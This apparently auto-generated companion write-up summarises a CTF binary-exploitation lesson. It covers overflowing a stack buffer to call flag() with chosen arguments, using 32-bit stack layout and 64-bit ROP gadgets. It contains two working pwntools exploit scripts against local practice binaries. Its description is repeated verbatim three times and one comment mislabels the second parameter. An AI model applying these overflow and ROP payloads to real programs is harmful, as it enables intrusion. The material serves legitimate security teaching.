# Exploiting Calling Conventions

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-87AEA1FB094D845F`
> Repository: ir0nstone/cybersec-notes
> Original path: binexp/stack/return-oriented-programming/exploiting-calling-conventions.md
> Source: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/stack/return-oriented-programming/exploiting-calling-conventions.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Unknown
**Difficulty:** 

## Description

The program expects the stack to be laid out like this before executing the function: So why don't we provide it like that? As well as the function, we also pass the return address and the parameters. Everything after the address of flag() will be part of the stack frame for the next function as it is expected to be there - just instead of using push instructions we just overwrote them manually.

## Concept

The program expects the stack to be laid out like this before executing the function: So why don't we provide it like that? As well as the function, we also pass the return address and the parameters. Everything after the address of flag() will be part of the stack frame for the next function as it is expected to be there - just instead of using push instructions we just overwrote them manually.

## Objective

Reproduce the documented solution for Exploiting Calling Conventions and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 32-bit
- 64-bit

## Tools

python, pwntools, file

## Phases

### analysis: 32-bit

The program expects the stack to be laid out like this before executing the function: So why don't we provide it like that? As well as the function, we also pass the return address and the parameters. Everything after the address of flag() will be part of the stack frame for the next function as it is expected to be there - just instead of using push instructions we just overwrote them manually.

```python
from pwn import *

p = process('./vuln-32')

payload = b'A' * 52            # Padding up to EIP
payload += p32(0x080491c7)     # Address of flag()
payload += p32(0x0)            # Return address - don't care if crashes when done
payload += p32(0xdeadc0de)     # First parameter
payload += p32(0xc0ded00d)     # Second parameter

log.info(p.clean())
p.sendline(payload)
log.info(p.clean())
```

**Expected:** return address and the parameters.

### analysis: 64-bit

Same logic, except we have to utilise the gadgets we talked about previously to fill the required registers \(in this case rdi and rsi as we have two parameters\). We have to fill the registers _before_ the function is called

```python
from pwn import *

p = process('./vuln-64')

POP_RDI, POP_RSI_R15 = 0x4011fb, 0x4011f9

payload = b'A' * 56            # Padding
payload += p64(POP_RDI)        # pop rdi; ret
payload += p64(0xdeadc0de)     # value into rdi -> first param
payload += p64(POP_RSI_R15)    # pop rsi; pop r15; ret
payload += p64(0xc0ded00d)     # value into rsi -> first param
payload += p64(0x0)            # value into r15 -> not important
payload += p64(0x40116f)       # Address of flag()
payload += p64(0x0)

log.info(p.clean())
p.sendline(payload)
log.info(p.clean())
```

## Source

- Repository: `ir0nstone/cybersec-notes`
- Path: `binexp/stack/return-oriented-programming/exploiting-calling-conventions.md`
- Commit: `9606cbb4d8cbef2cc7f33cc85e3391d218e576fa`
- URL: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/stack/return-oriented-programming/exploiting-calling-conventions.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
